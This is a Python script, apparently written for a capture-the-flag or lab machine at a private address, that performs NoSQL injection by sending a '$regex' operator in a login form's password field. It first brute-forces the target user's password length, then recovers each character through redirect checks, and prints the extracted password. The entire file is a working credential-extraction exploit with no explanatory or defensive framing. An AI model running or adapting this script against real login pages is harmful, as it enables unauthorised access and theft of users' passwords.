import requests
from urllib.parse import unquote_plus
import string

# Guessing the password length of the given user in the given URL
def guess_password_length(url, user):
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    session = requests.Session()
    for i in range(1,100):
        data = [
            ("user", f"{user}"),
            ("pass[$regex]", rf"^.{{{i}}}$"),
            ("remember", "on")
        ]
        if i == 1:
            data_dict = dict(data)
            user = data_dict.get("user")
            print("-" * 40)
            print(f"Enumerating for {user}")
        # Prepare request before sending
        req = requests.Request("POST", url, data=data, headers=headers)
        prepped = session.prepare_request(req)
        # print("-" * 40)
        # print(f"Attempting {i}")
        # print("Decoded body:", unquote_plus(prepped.body))
        response = session.send(prepped, timeout=(5,10))
        if response.history:
            for r in response.history:
                location = r.headers.get("Location")
                if location == "/sekr3tPl4ce.php":
                    num = i + 1
                    print("-" * 40)
                    print(f"Number of characters in {user}'s password is {i}")
                    print("-" * 40)
                    # print("Exiting...")
                    return i
                # print("Redirected:", r.status_code, location)
    return None


# Update the value of key pass[$regex] to find other characters
def update_new_value(data, value):
    for i, (k, v) in enumerate(data):
        if k == 'pass[$regex]':
            data[i] = (k, value)
            # print("Updated:", data[i])
            print("Updated regex to:", data[i][1])
            break

# Define the ordinal based on the number 
def ordinal(num):
    # small helper function to turn 1 -> 1st, 2 -> 2nd, 3 -> 3rd, etc.
    if 10 <= num % 100 <= 20:
        suffix = "th"
    else:
        suffix = {1: "st", 2: "nd", 3: "rd"}.get(num % 10, "th")
    return f"{num}{suffix}"

# Guessing Characters of Password Characters for the above password length in num variable
def guess_password_char(num, user):
    password_char = []
    chars = list(string.digits + string.ascii_lowercase + string.ascii_uppercase)
    # print(chars)
    session = requests.Session()
    headers = {"Content-Type": "application/x-www-form-urlencoded"}

    base_data = [
        ("user", "john"),
        ("pass[$regex]", rf"^$"),
        ("remember", "on")
    ]

    for n in range(num, 0, -1):
        char_position = (num - n) + 1
        print(f"Trying position length n = {n}  →  Guessing {ordinal(char_position)} character")
        found_for_this_n = False
        # dots that remain after the candidate character for this iteration
        dots = '.' * (n - 1)
        # prefix is all characters found so far (empty on first iteration)
        prefix = "".join(password_char)
        for ch in chars:
            # Build the regex: prefix + candidate ch + remaining dots
            pattern = rf"^{prefix}{ch}{dots}$"
            new_data = [
                ("user", f"{user}"),
                ("pass[$regex]", pattern),
                ("remember", "on")
            ]
            # Prepare request before sending
            req = requests.Request("POST", url, data=new_data, headers=headers)
            prepped = session.prepare_request(req)
            # print("Decoded body:", unquote_plus(prepped.body))
            response = session.send(prepped, timeout=(5,10))
            if response.history:
                for r in response.history:
                    location = r.headers.get("Location")
                    if location == "/sekr3tPl4ce.php":
                        # print("Match found:", unquote_plus(prepped.body))
                        password_char.append(ch)
                        # print("Current discovered prefix:", "".join(password_char))
                        # print("Exiting...")
                        found_for_this_n = True
                        break
            if found_for_this_n:
                break
        # prepare pass_value for update (prefix now includes the newly found ch if found)
        prefix = "".join(password_char)
        pass_value = f"{prefix}{dots}"
        update_new_value(base_data, pass_value)

        # print("Completed n =", n, "found_for_this_n =", found_for_this_n)
        # print("-" * 40)
    return pass_value

url = "http://10.10.134.174/login.php"
user = input("Enter username: ")
num = guess_password_length(url, user)
final_password = guess_password_char(num, user)
print("-" * 40)
print(f"{user}'s Password is: {final_password}")
print("-" * 40)